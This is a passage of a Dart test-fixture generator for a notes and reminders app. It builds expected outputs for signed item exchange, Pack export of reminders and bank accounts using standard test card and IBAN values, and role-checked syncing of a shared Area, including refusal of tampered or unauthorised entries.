      'later': changedOnce(
        ring,
        '"ring":{"escalation":3,"renag":15,"sound":"urgent","v":2}',
      ),
      'gong': changedOnce(ring, '"ring":{"renag":15,"sound":"gong"}'),
      'long': changedOnce('"ms":3000', '"ms":30000'),
      'zero': changedOnce('"renag":15', '"renag":0'),
      'mismatch': changedOnce(ownHash, 'e' * 64),
    };
    final refused = <String, String>{};
    for (final MapEntry(key: name, value: changed) in variants.entries) {
      final bytes = _signedSentItem(
        changed.replaceFirst(
          '"id":"${toUpdate.item.id}"',
          '"id":"${'f' * 31}${name.length}"',
        ),
        ada.signingKey,
      );
      File('${out.path}/$name.$sentItemExtension').writeAsBytesSync(bytes);
      try {
        openSentItem(ben, bytes);
        refused[name] = 'opened';
      } on NotASentItem {
        refused[name] = 'notASentItem';
      }
    }
    // Ben takes the later one: its Routines, the morning without a Ring.
    ids = 0xf00;
    _held = DateTime.utc(2026, 1, 8, 7);
    mark = ben.currentSeq();
    final laterBytes = File('${out.path}/later.$sentItemExtension')
        .readAsBytesSync();
    final laterNote =
        acceptSentItem(ben, openSentItem(ben, laterBytes).item) ??
        (throw StateError('Ben did not take the later one'));
    _writeAfter(ben, mark, File('${out.path}/later.jsonl'));

    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'routines': [
          for (final r in opened.item.routines) {'id': r.id, 'ring': r.ring?.toJson(withBytes: false), 'size': r.ring?.size},
        ],
        'accepted': got,
        'first': first,
        'rerung': [
          for (final r in changes.rerung) {
              'routine': r.routine,
              'from': r.from,
              'parts': [
                for (final MapEntry(:key, :value) in r.parts.entries) [key, value],
              ],
            },
        ],
        'empty': changes.isEmpty,
        'second': second,
        'adaEvening': pillsHash,
        'oldSoundHere': ben.sound(ownSoundOf(opened.item.routines[1].ring?.sound)!) != null,
        'refused': refused,
        'later': _ringsOf(ben, laterNote),
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// Ada exports her Health as a Pack whose Routines and Reminder carry
/// Rings, a sound of one's own among them and one whose bytes are not on
/// her Device (obf-1259, ADR 0043); Ben adds it. A Ring of a later
/// version is not taken, and a damaged one makes no Pack.
void _packRingFixture(Directory root) {
  final out = Directory('${root.path}/pack-ring')..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  DateTime wall(DateTime utc) => utc;
  try {
    final routines = Routines(ada);
    final health = Places(ada).addArea('Health');
    final note = Notes(ada).capture('Pills', place: health.id).id;
    final daily = Recurrence.parse('FREQ=DAILY');
    Schedule at(int hour) => Schedule(
      start: Day(2026, 1, 1),
      times: [ClockTime(hour, 0)],
      rule: daily,
    );
    final morning = routines.spawn(note, at(8)).id;
    routines
      ..setSound(morning, 'bell')
      ..setRenag(morning, const Duration(minutes: 10))
      ..setEscalation(morning, 3);
    final evening = routines.spawn(note, at(20)).id;
    routines
      ..setOwnSound(evening, _ownSound('pills'), name: 'Pills.m4a', ms: 2500)
      ..setEscalation(evening, 2);
    final refill = routines
        .spawn(
          note,
          Schedule(start: Day(2026, 1, 20), times: [ClockTime(9, 0)]),
        )
        .id;
    routines.setRenag(refill, const Duration(minutes: 20));
    // A sound of one's own whose bytes never came here: the Ring goes
    // without its sound.
    final walk = routines.spawn(note, at(10)).id;
    final missing = 'e' * 64;
    ada
      ..append(walk, RoutineKeys.soundFile(missing), '{"ms":1000}')
      ..append(
        walk,
        RoutineKeys.sound,
        '${RoutineKeys.ownSoundPrefix}$missing',
      );
    routines.setEscalation(walk, 1);
    _write(File('${out.path}/sender.jsonl'), _log(ada));

    _held = DateTime.utc(2026, 1, 10, 12);
    final pack = ada.packOf(health.id);
    Object? item(PackItem i) => {
      'key': i.key,
      'kind': i.kind.name,
      'note': i.note,
      'index': i.index,
      'size': i.size,
      'children': [for (final c in i.children) item(c)],
    };
    final file = ada.writePack(pack, pack.allKeys());
    File('${out.path}/pack.$packExtension').writeAsBytesSync(file);

    _held = DateTime.utc(2026, 1, 11, 18);
    var ids = 0x1100;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final opened = ben.openPack(file);
    var mark = ben.currentSeq();
    ben.addPack(
      opened,
      opened.pack.allKeys(),
      claim: true,
      wallClock: wall,
      suffix: 'Pack',
      noArea: 'From a Pack',
    );
    _writeAfter(ben, mark, File('${out.path}/added.jsonl'));
    String added(Store store) =>
        Notes(store)
            .all()
            .where((n) => n.text == 'Pills')
            .map((n) => n.id)
            .reduce((a, b) => a.compareTo(b) > 0 ? a : b);
    final read = _ringsOf(ben, added(ben));

    // Changed by hand: a Ring of a later version is not taken, a Re-nag
    // below 1 makes no Pack.
    final payload =
        (jsonDecode(utf8.decode(file)) as Map<String, Object?>)['pack']!
            as String;
    String changedOnce(String from, String to) {
      if (!payload.contains(from)) throw StateError('no $from to change');
      return payload.replaceFirst(from, to);
    }

    Uint8List packed(String payload) =>
        utf8.encode(jsonEncode({'pack': payload, 'type': 'oldbrainfix-pack'}));
    const ring = '"ring":{"escalation":3,"renag":10,"sound":"bell"}';
    final later = packed(
      changedOnce(
        ring,
        '"ring":{"escalation":3,"renag":10,"sound":"bell","v":2}',
      ),
    );
    final damaged = packed(changedOnce('"renag":10', '"renag":-1'));
    File('${out.path}/later.$packExtension').writeAsBytesSync(later);
    File('${out.path}/damaged.$packExtension').writeAsBytesSync(damaged);
    ids = 0x1200;
    mark = ben.currentSeq();
    final openedLater = ben.openPack(later);
    ben.addPack(
      openedLater,
      openedLater.pack.allKeys(),
      claim: true,
      wallClock: wall,
      suffix: 'Pack',
      noArea: 'From a Pack',
    );
    _writeAfter(ben, mark, File('${out.path}/later.jsonl'));
    final laterRead = _ringsOf(ben, added(ben));
    var refused = 'opened';
    try {
      ben.openPack(damaged);
    } on NotAPack {
      refused = 'notAPack';
    }

    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'items': [for (final i in pack.tree()) item(i)],
        'allSize': pack.size(pack.allKeys()),
        'startSize': pack.size(pack.exportTicks()),
        'rings': [for (final r in opened.pack.notes.single.routines) r.ring?.toJson(withBytes: false)],
        'read': read,
        'later': laterRead,
        'damaged': refused,
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// Ada exports her People as a Pack (obf-1363, ADR 0092): Anna Weber
/// holding her Sparkasse with IBAN, BIC, holder and currency and a second
/// bank account whose IBAN fails its check, and Ada's own card Account
/// with an IBAN, a card and a Transaction, which stay home with Mine. Ben
/// adds it, then again without the Person, whose Relation stays out.
void _packAccountsFixture(Directory root) {
  final out = Directory('${root.path}/pack-accounts')
    ..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  DateTime wall(DateTime utc) => utc;
  try {
    final accounts = AccountNotes(ada);
    final people = Places(ada).addArea('People').id;
    final anna = PersonNotes(ada).add('Anna Weber', place: people);
    final sparkasse = accounts.addBankAccount(
      anna,
      name: 'Sparkasse',
      iban: 'de89 3704 0044 0532 0130 00',
      bic: 'cobadeffxxx',
      holder: ' Anna M. Weber ',
    );
    accounts.setCurrency(sparkasse, 'EUR');
    accounts.addBankAccount(anna, iban: 'DE88 3704 0044 0532 0130 00');
    final visa = Notes(ada).capture('Visa', place: people).id;
    accounts
      ..make(visa, 'EUR')
      ..setDetails(
        visa,
        iban: 'GB82 WEST 1234 5698 7654 32',
        bic: null,
        holder: 'A. Lovelace',
      )
      ..setCard(
        visa,
        number: '4111 1111 1111 1111',
        expiry: '05/27',
        nameOnCard: 'ADA LOVELACE',
        code: '737',
      )
      ..add(visa, date: Day(2026, 1, 1), amount: -7777, payee: 'Secret payee');
    _write(File('${out.path}/sender.jsonl'), _log(ada));

    _held = DateTime.utc(2026, 1, 10, 12);
    final pack = ada.packOf(people);
    Object? item(PackItem i) => {
      'key': i.key,
      'kind': i.kind.name,
      'note': i.note,
      'index': i.index,
      'size': i.size,
      'children': [for (final c in i.children) item(c)],
    };
    final file = ada.writePack(pack, pack.allKeys());
    File('${out.path}/pack.$packExtension').writeAsBytesSync(file);
    final text = utf8.decode(file);

    _held = DateTime.utc(2026, 1, 11, 18);
    var ids = 0x1100;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final opened = ben.openPack(file);
    var mark = ben.currentSeq();
    ben.addPack(
      opened,
      opened.pack.allKeys(),
      claim: true,
      wallClock: wall,
      suffix: 'Pack',
      noArea: 'From a Pack',
    );
    _writeAfter(ben, mark, File('${out.path}/added.jsonl'));
    const texts = [
      'Anna Weber',
      'Sparkasse',
      'DE88 3704 0044 0532 0130 00',
      'Visa',
    ];
    Map<String, Object?> read() => {
      for (final t in texts)
        if (_newestNote(ben, t) case final id?) t: _packAccountOf(ben, id),
    };
    final added = read();
    final held = _newestNote(ben, 'Sparkasse') ?? '';
    final holders = [for (final h in AccountNotes(ben).holdersOf(held)) h.name];
    final found = {
      for (final query in [
        'DE89370400440532013000',
        'de89 3704 0044',
        '05320130',
        'DE88 3704',
      ])
        query: [for (final n in Search(ben).notes(query)) n.id],
    };

    // Again without the Person: the Relation stays out.
    ids = 0x1200;
    mark = ben.currentSeq();
    final person = opened.pack.notes.indexWhere((n) => n.text == 'Anna Weber');
    ben.addPack(
      opened,
      opened.pack.tick(opened.pack.allKeys(), PackItemKeys.note(person), false),
      claim: true,
      wallClock: wall,
      suffix: 'Pack',
      noArea: 'From a Pack',
    );
    _writeAfter(ben, mark, File('${out.path}/unticked.jsonl'));

    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'items': [for (final i in pack.tree()) item(i)],
        'allSize': pack.size(pack.allKeys()),
        'startSize': pack.size(pack.exportTicks()),
        'leaks': {
          for (final leak in ['4111', 'ADA LOVELACE', '737', '2027-05', '7777', 'Secret payee', 'mine', 'card_']) leak: text.contains(leak),
        },
        'accounts': [for (final n in opened.pack.notes) n.account?.toJson()],
        'relations': [
          for (final r in opened.pack.relations) [r.from, r.to],
        ],
        'added': added,
        'holders': holders,
        'search': found,
        'unticked': read(),
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// The newest Note of [store] whose text is [text], by id; null for
/// none.
String? _newestNote(Store store, String text) {
  String? newest;
  for (final n in Notes(store).all()) {
    if (n.text != text) continue;
    if (newest == null || n.id.compareTo(newest) > 0) newest = n.id;
  }
  return newest;
}

/// What the `pack-accounts` fixture reads of the Note [id] of [store]:
/// its Account, how many Transactions it has, and the Relations it
/// holds and those pointing at it, each as its kind and the other Note.
Map<String, Object?> _packAccountOf(Store store, String id) {
  final accounts = AccountNotes(store);
  final a = accounts.byNote(id);
  final relations = Relations(store);
  return {
    'id': id,
    'account': a == null
        ? null
        : {
            'iban': a.iban,
            'ibanValid': a.ibanValid,
            'bic': a.bic,
            'holder': a.holder,
            'currency': a.currency,
            'mine': a.isMine,
            'card': a.card != null,
          },
    'transactions': accounts.transactions(id).length,
    'holds': [
      for (final r in relations.heldBy(id)) [r.kind, r.target],
    ],
    'heldBy': [
      for (final r in relations.pointingAt(id)) [r.kind, r.holder],
    ],
  };
}

/// What the `backup-notes` fixture reads of the Account [id] of [store]
/// taken back (obf-1383): whether it is Mine, its card, its balance and
/// its Transactions as they list; its removed Transactions with when they
/// were removed, and its import columns (obf-1391).
Map<String, Object?> _takenAccountOf(Store store, String id) {
  final accounts = AccountNotes(store);
  final a = accounts.byNote(id);
  final columns = AccountStatements(store).importColumns(id);
  return {
    'mine': a?.isMine,
    'card': switch (a?.card) {
      final c? => {
        'number': c.number,
        'expiry': c.expiry,
        'nameOnCard': c.nameOnCard,
        'code': c.code,
      },
      null => null,
    },
    'balance': accounts.balance(id),
    'transactions': [
      for (final t in accounts.transactions(id))
        {
          'date': '${t.date}',
          'amount': t.amount,
          'payee': t.payee,
          'category': t.category,
          'text': t.text,
        },
    ],
    'removed': [
      for (final t in accounts.removedTransactions(id))
        {
          'date': '${t.date}',
          'amount': t.amount,
          'written': t.written.toIso8601String(),
          'trashed': store.current(t.id, TransactionKeys.trashed),
        },
    ],
    'columns': columns?.encode(),
  };
}

/// The Profiles of other people [store] keeps, as its `person:`
/// settings.
List<List<String>> _personSettings(Store store) => [
  for (final (key, value) in store.localSettingsWithPrefix('person:'))
    [key, value],
];

/// What [store] holds of the accepted Note [id]: the Note, its
/// Sections and every Routine and Reminder of it, those in the trash too.
Map<String, Object?> _received(Store store, String id) => {
  'note': _note(Notes(store).byId(id)!),
  'sections': [for (final s in Notes(store).sections(id)) _section(s)],
  'routines': [
    for (final r in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
      if (Routines(store).byId(r) case final routine? when routine.noteId == id)
        _routine(routine),
  ],
};

Map<String, Object?> _schedule(Schedule s) => {
  'start': '${s.start}',
  'times': [for (final t in s.times) '$t'],
  'rule': s.rule?.format(),
};

/// What the roles of [area] come to on [store]: this Device's access,
/// the people, what it may change and every entry no role allows.
Map<String, Object?> _roles(Store store, String area, List<String> ids) => {
  'access': store.accessIn(area).name,
  'shared': store.isShared(area),
  'people': [
    for (final p in store.people(area))
      {
        'id': p.id,
        'name': store.personShown(p.id).name,
        'role': p.role?.name,
        'devices': p.devices,
      },
  ],
  'authors': {for (final id in ids) id: store.authorOf(id)?.id},
  'mayChange': {for (final id in ids) id: store.mayChange(id)},
  'mayManage': store.mayManage(area),
  'ignored': store.judged.ignored.toList()..sort(),
  'routines': [
    for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
      if (Routines(store).byId(id) case final r?) _routine(r),
  ],
};

/// Writes the entries [store] holds after the mark [seq] to [file].
void _writeAfter(Store store, int seq, File file) {
  final out = StringBuffer();
  for (final e in store.entriesAfter(seq)) {
    out.writeln(jsonEncode(e.toJson()));
  }
  _write(file, out.toString());
}

/// Ann shares her Household, a Starter Set Area, with Ben as a Member and
/// keeps her Health and Unsorted Notes private; Ben writes what a Member
/// may and, as a modified app would, what not; Ann files a Note into the
/// Area, they sync, she makes Ben a Manager and then removes him. Every
/// write of the sharing itself, and every session, is at a held clock so
/// the desktop core writes the same.
Future<void> _sharedFixture(Directory root) async {
  final out = Directory('${root.path}/shared');
  final keep = secretBytes;
  secretBytes = _counted(300);
  final ann = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    Places(ann).plantStarterSet({'household', 'kitchen', 'health'});
    final kitchen = Places.starterId(PlaceKeys.typeTopic, 'kitchen');
    final health = Places.starterId(PlaceKeys.typeArea, 'health');
    final milk = Notes(ann).capture('Buy milk', place: kitchen);
    final bins = Routines(ann).spawn(
      milk.id,
      Schedule(
        start: Day(2026, 1, 5),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    final blood = Notes(ann).capture('Blood results', place: health);
    final loose = Notes(ann).capture('Fix the tap');
    final hot = Notes(ann).amend(loose.id, 'The hot one').id;
    // Ann's Amend in the Area, which Ben may not edit (#183).
    final litres = Notes(ann).amend(milk.id, 'Two litres').id;
    // A Note in the Area with every captured detail (ADR 0037), at a
    // Named Place of Ann's own.
    NamedPlaces(ann).add('Work', Coordinates(52.52, 13.405), radius: 100);
    final toner = Notes(ann)
        .capture(
          'Order toner',
          place: kitchen,
          sourceApp: const SourceApp('org.example.chat', label: 'Chat'),
        )
        .id;
    Notes(ann)
      ..locate(toner, Coordinates(52.52, 13.405))
      ..attachContext(
        toner,
        calendarEvents: ['Katzenklo'],
        bluetoothDevices: ['Headset'],
      );
    Notes(ben).capture('Ben private');
    // Their Profiles: Ann named hers, Ben's has the defaults.
    ann
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ann');
    ben.applyProfileDefaults(name: 'Ben');
    ann.ensureAreaKeys();
    ben.ensureAreaKeys();
    _write(File('${out.path}/before.jsonl'), _log(ann));
    _write(File('${out.path}/joiner.jsonl'), _log(ben));
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({'host': _keySettings(ann), 'joiner': _keySettings(ben)})}\n',
    );

    // Ann shares the Household: fresh ids, she its first Manager.
    var ids = 0x100;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final shareAt = DateTime.utc(2026, 2, 1, 9);
    _held = shareAt;
    var mark = ann.currentSeq();
    final area = ann.share(Places.starterId(PlaceKeys.typeArea, 'household'));
    _writeAfter(ann, mark, File('${out.path}/share.jsonl'));
    // The moved Area's key, made here so the desktop core holds the same.
    ann.ensureAreaKeys();
    final keysAfterShare = _keySettings(ann);

    // Her desktop invites Ben's phone: he sends nothing of his own but
    // his Profile, which her desktop shows before it answers.
    final sessionAt = DateTime.utc(2026, 2, 1, 10);
    _held = sessionAt;
    final invite = Invite(area, role: AreaRole.member);
    final request = syncRequest(
      ben,
      ann.versionVector(),
      name: 'Phone',
      hostDevice: ann.deviceId,
      pin: '246810',
      invited: true,
    );
    final done = answerSync(ann, request, name: 'Desk', inviting: invite)!;
    _write(File('${out.path}/request.json'), '${_json.convert(request)}\n');
    _write(File('${out.path}/answer.json'), '${_json.convert(done.answer)}\n');
    applyAnswer(ben, done.answer, shared: true);
    for (final (store, peer, name) in [
      (ann, ben.deviceId, 'Phone'),
      (ben, ann.deviceId, 'Desk'),
    ]) {
      store.rememberDevice(
        PairedDevice(
          id: peer,
          name: name,
          fingerprint: '',
          host: null,
          port: null,
          lastSync: sessionAt,
          shared: true,
        ),
      );
    }
    final afterInvite = {
      'host': _expected(ann)..remove('device'),
      'joiner': _expected(ben)..remove('device'),
      'hostPeople': _people(ann),
      'joinerPeople': _people(ben),
    };

    // Ann gives Ben a name and picture for herself alone (#52): kept in
    // her log under the personal key, never sent to Ben.
    final overrideAt = DateTime.utc(2026, 2, 1, 10, 15);
    _held = overrideAt;
    final benId = ben.ownProfile!.id;
    final overridePicture = squareProfilePicture(_gradient(40, 30))!;
    _writeBytes(File('${out.path}/override.jpg'), overridePicture);
    mark = ann.currentSeq();
    ann
      ..setOverrideName(benId, 'Benny')
      ..setOverridePicture(benId, overridePicture);
    _writeAfter(ann, mark, File('${out.path}/override.jsonl'));
    final overridden = {
      'person': benId,
      'shown': ann.personShown(benId).name,
      'theirs': ann.personTheirs(benId).name,
    };

    // Ann makes a Checklist in the Area and takes it off her own Agenda
    // (#143), and a Shopping List she shows each open Line of (#186):
    // choices kept like an Override, so Ben's Agenda shows them his way.
    final agendaAt = DateTime.utc(2026, 2, 1, 10, 20);
    _held = agendaAt;
    ids = 0x200;
    mark = ann.currentSeq();
    final trip = Notes(ann).capture('Trip\nTent\nTorch', place: area).id;
    Checklists(ann)
      ..make(trip)
      ..setOnAgenda(trip, ListOnAgenda.off);
    final groceries = Notes(ann)
        .capture('Groceries\nMilk\nEggs', place: area)
        .id;
    ShoppingLists(ann)
      ..make(groceries)
      ..setOnAgenda(groceries, ShoppingOnAgenda.lines);
    _writeAfter(ann, mark, File('${out.path}/agenda.jsonl'));

    // Ann renames herself and syncs through a shared folder: her Profile
    // and Ben's go sealed under the Household's key, and Ben reads hers.
    final folderAt = DateTime.utc(2026, 2, 1, 10, 30);
    _held = folderAt;
    ann.renameOwnProfile('Ann Lovelace');
    final folder = MemorySyncFolder();
    final nonces = _counted(2000);
    await folderSync(ann, folder, nonce: () => nonces(sealNonceBytes));
    final profilesFile = profilesFileName(
      ann.deviceId,
      ann.areaKeys().firstWhere((k) => k.scope == area).id,
    );
    _writeBytes(
      File('${out.path}/$profilesFile'),
      (await folder.read('keys', profilesFile))!,
    );
    await folderSync(ben, folder);
    if (ben.personShown(ann.ownProfile!.id).name != 'Ann Lovelace') {
      throw StateError('Ben did not read Ann\'s Profile from the folder');
    }
    final afterFolder = {
      'profilesFile': profilesFile,
      'joinerPeople': _people(ben),
    };

    // Ann removes the place and the calendar event from her Note in the
    // Area: two nulls, no ids drawn (ADR 0037); and edits her Amend of the
    // Note she keeps private for now (#183), no Box in it, no id drawn.
    final capturedAt = DateTime.utc(2026, 2, 1, 10, 45);
    _held = capturedAt;
    mark = ann.currentSeq();
    Notes(ann)
      ..removeCaptured(toner, CapturedDetail.place)
      ..removeCaptured(toner, CapturedDetail.event)
      ..editSection(hot, 'The hot one, it drips');
    _writeAfter(ann, mark, File('${out.path}/captured.jsonl'));

    // Ben, a Member: his own Note, an Amend and its edit and a Done
    // count; a text his machine read on Ann's Note (obf-1234), editing
    // and trashing her Note, editing her Amend, removing that text or a
    // captured detail of Ann's, renaming the Area, rescheduling and a
    // Topic and a Routine of his own are ignored everywhere.
    _held = DateTime.utc(2026, 2, 1, 11);
    mark = ben.currentSeq();
    if (Notes(ben).mayRemoveCaptured(toner, CapturedDetail.device)) {
      throw StateError('a Member may remove a detail of Ann\'s Note');
    }
    if (Notes(ben).mayEditSection(litres)) {
      throw StateError('a Member may edit Ann\'s Amend');
    }
    try {
      Notes(ben).editSection(litres, 'Ten litres');
      throw StateError('a Member edited Ann\'s Amend');
    } on StateError catch (e) {
      if (e.message.startsWith('a Member')) rethrow;
    }
    if (ben.currentSeq() != mark) {
      throw StateError('a refused edit wrote something');
    }
    final topic = Places(ben).topics(area).single.id;
    // A Member's own choice for Ann's Shopping List, on his Agenda alone.
    ShoppingLists(ben).setOnAgenda(groceries, ShoppingOnAgenda.count);
    final own = Notes(ben).capture('Ben buys bread', place: topic);
    Notes(ben).edit(own.id, 'Ben buys rye bread');
    final oat = Notes(ben).amend(milk.id, 'Oat milk please').id;
    Notes(ben).editSection(oat, 'Oat milk, two litres');
    Routines(ben).markDone(bins.id, Occurrence(Day(2026, 2, 1), _at(8)));
    // As a version before or a modified app would write them: a Photo
    // Text on Ann's Note and its removal, neither a Member's to write.
    ben.append(milk.id, NoteKeys.ocr('cd' * 32), 'Oat milk 1,29');
    ben.append(milk.id, NoteKeys.ocr('cd' * 32), null);
    ben.append(toner, NoteKeys.bluetooth, null);
    ben.append(
      litres,
      SectionKeys.text,
      StoredText.of(TextFormats.plain, 'Ten litres').encode(),
    );
    Notes(ben).edit(milk.id, 'Buy beer');
    Notes(ben).trash(milk.id);
    Places(ben).rename(area, "Ben's");
    Routines(ben)
        .reschedule(bins.id, Schedule(start: Day(2026, 1, 5), times: [_at(6)]));
    ben.batch(() {
      ben.append('topic:garage', PlaceKeys.type, PlaceKeys.typeTopic);
      ben.append('topic:garage', PlaceKeys.area, area);
      ben.append('topic:garage', PlaceKeys.name, 'Garage');
      ben.append('routine:ben', RoutineKeys.type, RoutineKeys.typeRoutine);
      ben.append('routine:ben', RoutineKeys.note, own.id);
      ben.append('routine:ben', RoutineKeys.start, '2026-02-03');
      // And a grant of his own making.
      ben.append(
        area,
        ShareKeys.role(ben.deviceId),
        const Grant(AreaRole.manager, 'nobody').encode(),
      );
    });
    _writeAfter(ben, mark, File('${out.path}/member.jsonl'));

    // Ann files the Note she captured Unsorted into the Area, and writes
    // one more private one.
    _held = DateTime.utc(2026, 2, 1, 11, 30);
    mark = ann.currentSeq();
    Notes(ann).file(loose.id, area);
    Notes(ann).capture('Still private');
    _writeAfter(ann, mark, File('${out.path}/owner.jsonl'));

    // They sync as paired Devices: only the Area, the filed Note whole.
    final syncAt = DateTime.utc(2026, 2, 1, 12);
    _held = syncAt;
    final request2 = syncRequest(
      ben,
      ann.versionVector(),
      name: 'Phone',
      hostDevice: ann.deviceId,
    );
    final done2 = answerSync(ann, request2, name: 'Desk')!;
    _write(File('${out.path}/request2.json'), '${_json.convert(request2)}\n');
    _write(
      File('${out.path}/answer2.json'),
      '${_json.convert(done2.answer)}\n',
    );
    applyAnswer(ben, done2.answer, shared: true);
    final checked = [milk.id, own.id, loose.id, blood.id];
    final after = {
      'host': _expected(ann)..remove('device'),
      'joiner': _expected(ben)..remove('device'),
      'hostRoles': _roles(ann, area, checked),
      'joinerRoles': _roles(ben, area, checked),
      'hostAgenda': [
        for (final r in Checklists(ann).agendaRows()) r.list.noteId,
      ],
      'joinerAgenda': [
        for (final r in Checklists(ben).agendaRows()) r.list.noteId,
      ],
      'hostShopping': _shoppingRows(ann),
      'joinerShopping': _shoppingRows(ben),
    };
    // What no role allows of the Topic and the Routine Ben made up lies
    // nowhere for him, so it never even went to Ann.
    if (ben.allEntries().any((e) => e.entity.startsWith(OverrideKeys.prefix))) {
      throw StateError('Ann\'s Override reached Ben');
    }
    if (ben.allEntries().any(
          (e) =>
              e.entity.startsWith(ChecklistKeys.agendaPrefix) &&
              e.device != ben.deviceId,
        ) ||
        Checklists(ann).onAgenda(trip) != ListOnAgenda.off ||
        Checklists(ben).onAgenda(trip) != ListOnAgenda.lines ||
        Notes(ben).byId(trip) == null) {
      throw StateError('Ann\'s Agenda choice reached Ben');
    }
    if (ann.allEntries().any(
          (e) =>
              e.entity.startsWith(ChecklistKeys.agendaPrefix) &&
              e.device == ben.deviceId,
        ) ||
        ShoppingLists(ann).onAgenda(groceries) != ShoppingOnAgenda.lines ||
        ShoppingLists(ben).onAgenda(groceries) != ShoppingOnAgenda.count) {
      throw StateError('a Shopping List\'s Agenda choice reached the other');
    }
    if (Notes(ben).byId(blood.id) != null ||
        Notes(ben).byId(loose.id)?.text != 'Fix the tap' ||
        Notes(ann).byId(milk.id)?.text != 'Buy milk') {
      throw StateError('the two Devices of the shared fixture disagree');
    }
    for (final store in [ann, ben]) {
      final notes = Notes(store);
      if (notes.section(litres)?.text != 'Two litres' ||
          notes.section(litres)?.modified != null ||
          notes.section(oat)?.editedBy?.id != ben.ownProfile?.id ||
          notes.section(hot)?.editedBy?.id != ann.ownProfile?.id) {
        throw StateError('an edit of an Amend went wrong');
      }
    }
    for (final store in [ann, ben]) {
      final context = Notes(store).byId(toner)?.context;
      if (context == null ||
          context.location != null ||
          context.calendarEvents.isNotEmpty ||
          context.bluetoothDevices.isEmpty) {
        throw StateError('a removal of a captured detail went wrong');
      }
    }

    // Ann makes Ben a Manager, then removes him.
    final person = ann
        .people(area)
        .firstWhere((p) => ann.personTheirs(p.id).name == 'Ben')
        .id;
    final roleAt = DateTime.utc(2026, 2, 1, 13);
    _held = roleAt;
    mark = ann.currentSeq();
    ann.setRole(area, person, AreaRole.manager);
    _writeAfter(ann, mark, File('${out.path}/role.jsonl'));
    // Ben learns of it, then reschedules the Routine and renames the
    // Topic as a Manager: both count now, his edit as a Member still not.
    void session(DateTime at) {
      _held = at;
      final asked = syncRequest(
        ben,
        ann.versionVector(),
        name: 'Phone',
        hostDevice: ann.deviceId,
      );
      applyAnswer(
        ben,
        answerSync(ann, asked, name: 'Desk')!.answer,
        shared: true,
      );
    }

    final promoteSyncAt = DateTime.utc(2026, 2, 1, 13, 15);
    session(promoteSyncAt);
    _held = DateTime.utc(2026, 2, 1, 13, 30);
    mark = ben.currentSeq();
    Routines(ben).reschedule(
      bins.id,
      Schedule(
        start: Day(2026, 1, 5),
        times: [_at(9)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    Places(ben).rename(topic, 'Fridge');
    _writeAfter(ben, mark, File('${out.path}/manager.jsonl'));
    final managerSyncAt = DateTime.utc(2026, 2, 1, 13, 45);
    session(managerSyncAt);
    final promoted = {
      'host': _roles(ann, area, checked),
      'joiner': _roles(ben, area, checked),
    };
    if (Routines(ann).byId(bins.id)?.schedule.times.single != _at(9) ||
        Places(ann).topicById(topic)?.name != 'Fridge' ||
        Notes(ann).byId(milk.id)?.text != 'Buy milk') {
      throw StateError('the Manager of the shared fixture did not count');
    }
    final removeAt = DateTime.utc(2026, 2, 1, 14);
    _held = removeAt;
    mark = ann.currentSeq();
    ann.removePerson(area, person);
    _writeAfter(ann, mark, File('${out.path}/remove.jsonl'));
    final lastAt = DateTime.utc(2026, 2, 1, 15);
    _held = lastAt;
    final request3 = syncRequest(
      ben,
      ann.versionVector(),
      name: 'Phone',
      hostDevice: ann.deviceId,
    );
    final done3 = answerSync(ann, request3, name: 'Desk')!;
    _write(
      File('${out.path}/answer3.json'),
      '${_json.convert(done3.answer)}\n',
    );
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({'area': area, 'person': person, 'ids': 0x100, 'keysAfterShare': keysAfterShare, 'shareAt': shareAt.toIso8601String(), 'sessionAt': sessionAt.toIso8601String(), 'overrideAt': overrideAt.toIso8601String(), 'override': overridden, 'agendaAt': agendaAt.toIso8601String(), 'agendaIds': 0x200, 'agendaNote': trip, 'agendaShopping': groceries, 'folderAt': folderAt.toIso8601String(), 'afterFolder': afterFolder, 'capturedAt': capturedAt.toIso8601String(), 'capturedNote': toner, 'editedSection': hot, 'refusedSection': litres, 'syncAt': syncAt.toIso8601String(), 'roleAt': roleAt.toIso8601String(), 'promoteSyncAt': promoteSyncAt.toIso8601String(), 'managerSyncAt': managerSyncAt.toIso8601String(), 'removeAt': removeAt.toIso8601String(), 'lastAt': lastAt.toIso8601String(), 'afterInvite': afterInvite, 'after': after, 'promoted': promoted, 'removed': _roles(ann, area, checked)})}\n',
    );
  } finally {
    secretBytes = keep;
    ann.close();
    ben.close();
  }
}

/// Every local setting of [store] but its own key, by key.
List<List<String>> _settings(Store store) => [
  for (final (key, value) in store.localSettingsWithPrefix(''))
    if (key != 'device' && key != 'signseed') [key, value],
];

/// What blocking left on [store]: the entries it holds, how far it tells
/// others it holds each Device, its refusal marks, its Profiles of other
/// people as kept, the people blocked and the photos it holds.
Map<String, Object?> _blockState(Store store, List<String> photos) => {
  'entries': [for (final e in store.allEntries()) e.id],
  'vector': Map.fromEntries(
    store.versionVector().entries.toList()
      ..sort((a, b) => a.key.compareTo(b.key)),
  ),
  'refused': [
    for (final (key, value) in store.localSettingsWithPrefix('refused:'))
      [key, value],
  ],
  'people': [
